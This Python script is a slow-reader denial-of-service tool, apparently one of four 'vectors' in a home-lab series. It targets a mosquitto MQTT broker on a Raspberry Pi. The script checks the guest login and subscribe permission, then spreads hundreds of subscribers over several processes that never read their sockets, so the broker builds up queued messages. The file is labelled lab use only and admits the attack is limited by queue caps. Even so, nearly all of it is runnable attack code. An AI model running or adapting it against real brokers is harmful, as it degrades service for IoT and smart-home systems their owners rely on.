#!/usr/bin/env python3
"""slow_reader.py — LAB USE ONLY. Runs on Mac, targets Pi mosquitto.

Vector 4/4: slow / non-reading subscriber — server-side queue buildup (MQTT 3.1.1).

Clients subscribe and then never read their sockets, so the broker queues
undelivered messages for them and their kernel send buffers fill.

HONEST LIMITATION for the guest account — this is the WEAKEST vector here:
 - mosquitto's per-client defaults cap the drain: max_queued_messages 1000 and
   max_inflight_messages 20 (neither is raised in mosquitto.conf), so each
   non-reading client buffers at most ~1000 messages before the broker drops
   further ones.
 - guest may SUBSCRIBE to smarthome/door/info but may NOT publish to it, so
   these readers are only fed by the real door device's (low-rate) info events.
   You cannot feed your own slow readers with the guest account.
Multiprocessing (improvement #1) is used mainly to hold more subscribers than one
process's `ulimit -n` allows; the bite still comes from max_queued_messages.

Password (improvement #2): $MQTT_GUEST_PASSWORD or prompted; never stored.
Stats (improvement #4): per-process count of subscribers held.
Preflight (improvement #3): one MQTT 3.1.1 CONNACK + SUBACK check (subscribe
authorization IS verifiable in 3.1.1 via the SUBACK reason code).
"""

import getpass
import os
import signal
import ssl
import sys
import threading
import time
from multiprocessing import Event, Process

import paho.mqtt.client as mqtt

# ── CONFIG ──────────────────────────────────────────────────────────────
BROKER_IP        = "192.168.0.16"
HOSTNAME         = "pi5mqttserver.local"   # cert SAN covers this name and the IP
PORT             = 8883
USER             = "guest"
CA_FILE          = os.path.expanduser("~/mqtt-ca/ca.crt")

SUB_TOPIC        = "smarthome/door/info"   # guest: subscribe allowed
PROCESSES        = os.cpu_count() or 4     # subscriber-holding processes
SUBS_PER_PROC    = 50                      # non-reading subscribers per process
KEEPALIVE        = 3600
QOS              = 1                        # QoS 1 is what gets queued per client
STATS_INTERVAL   = 5


def get_password():
    return os.environ.get("MQTT_GUEST_PASSWORD") or \
        getpass.getpass(f"MQTT password for '{USER}': ")


def make_client(cid, password):
    """paho MQTT 3.1.1 client with TLS + auth."""
    c = mqtt.Client(mqtt.CallbackAPIVersion.VERSION2,
                    client_id=cid, clean_session=True,
                    reconnect_on_failure=False)
    c.username_pw_set(USER, password)
    c.tls_set(ca_certs=CA_FILE, cert_reqs=ssl.CERT_REQUIRED)
    return c


# ── PREFLIGHT (verify-once, MQTT 3.1.1: CONNACK + SUBACK) ─────────────────
def preflight(password, sub_topic):
    """Verify TLS, authentication (CONNACK) and subscribe authorization (SUBACK)
    once before launching. Both are checkable in MQTT 3.1.1 (SUBACK returns the
    granted QoS or 0x80 on refusal)."""
    state = {"conn": None, "sub": None}
    ev = {"conn": threading.Event(), "sub": threading.Event()}

    def on_connect(client, userdata, flags, reason_code, properties):
        state["conn"] = reason_code
        ev["conn"].set()

    def on_subscribe(client, userdata, mid, reason_codes, properties):
        state["sub"] = reason_codes[0]
        ev["sub"].set()

    c = make_client("preflight", password)
    c.on_connect = on_connect
    c.on_subscribe = on_subscribe
    try:
        c.connect(HOSTNAME, PORT)
    except Exception as e:
        print(f"[preflight] FAILED to connect: {type(e).__name__}: {e}",
              file=sys.stderr, flush=True)
        return False
    c.loop_start()
    try:
        if not ev["conn"].wait(10):
            print("[preflight] no CONNACK within 10s", file=sys.stderr, flush=True)
            return False
        if state["conn"].is_failure:
            print(f"[preflight] authentication REFUSED: {state['conn']}",
                  file=sys.stderr, flush=True)
            return False
        print(f"[preflight] authenticated OK ({state['conn']}).",
              file=sys.stderr, flush=True)

        c.subscribe(sub_topic, qos=QOS)
        if not ev["sub"].wait(10):
            print(f"[preflight] no SUBACK for {sub_topic}", file=sys.stderr, flush=True)
            return False
        if state["sub"].is_failure:
            print(f"[preflight] NOT authorized to subscribe {sub_topic}: "
                  f"{state['sub']}", file=sys.stderr, flush=True)
            return False
        print(f"[preflight] subscribe {sub_topic} authorized ({state['sub']}).",
              file=sys.stderr, flush=True)
        return True
    finally:
        c.loop_stop()
        try:
            c.disconnect()
        except Exception:
            pass


# ── SLOW-READER HOLD (connect + subscribe, then never read) ───────────────
def _run_hold_sub(proc_index, password, stop):
    signal.signal(signal.SIGINT, signal.SIG_IGN)
    clients = []
    for _ in range(SUBS_PER_PROC):
        if stop.is_set():
            break
        try:
            c = make_client("", password)
            c.connect(HOSTNAME, PORT, keepalive=KEEPALIVE)
            c.subscribe(SUB_TOPIC, qos=QOS)
            # No loop: the SUBSCRIBE is flushed on send, but we never read, so the
            # broker queues PUBLISH packets for us up to max_queued_messages.
            clients.append(c)
        except Exception as e:
            print(f"[proc {proc_index}] open error: {type(e).__name__}: {e}",
                  file=sys.stderr, flush=True)
    print(f"[proc {proc_index}] holding {len(clients)} non-reading subscribers on "
          f"{SUB_TOPIC}.", file=sys.stderr, flush=True)
    while not stop.is_set():
        time.sleep(STATS_INTERVAL)
    for c in clients:
        try:
            c.disconnect()
        except Exception:
            pass


# ── MAIN ────────────────────────────────────────────────────────────────
if __name__ == "__main__":
    password = get_password()
    total = PROCESSES * SUBS_PER_PROC

    print("=" * 50, file=sys.stderr, flush=True)
    print(f" Target   : {BROKER_IP} (connecting as {HOSTNAME})", file=sys.stderr, flush=True)
    print(f" Subs     : {PROCESSES} procs x {SUBS_PER_PROC} = {total}  on {SUB_TOPIC}  QoS {QOS}",
          file=sys.stderr, flush=True)
    print(" Note     : bounded by max_queued_messages; guest can't self-feed.",
          file=sys.stderr, flush=True)
    print("=" * 50, file=sys.stderr, flush=True)

    if not preflight(password, SUB_TOPIC):
        print("[ABORT] Fix network / cert / credentials / ACLs.", file=sys.stderr, flush=True)
        sys.exit(1)

    stop = Event()
    procs = [Process(target=_run_hold_sub, args=(i, password, stop)) for i in range(PROCESSES)]
    for p in procs:
        p.start()
    print(f"[active] {total} non-reading subscribers up. Ctrl+C to stop.",
          file=sys.stderr, flush=True)
    try:
        while any(p.is_alive() for p in procs):
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[!] Stopping...", file=sys.stderr, flush=True)
        stop.set()
    for p in procs:
        p.join(timeout=10)
        if p.is_alive():
            p.terminate()
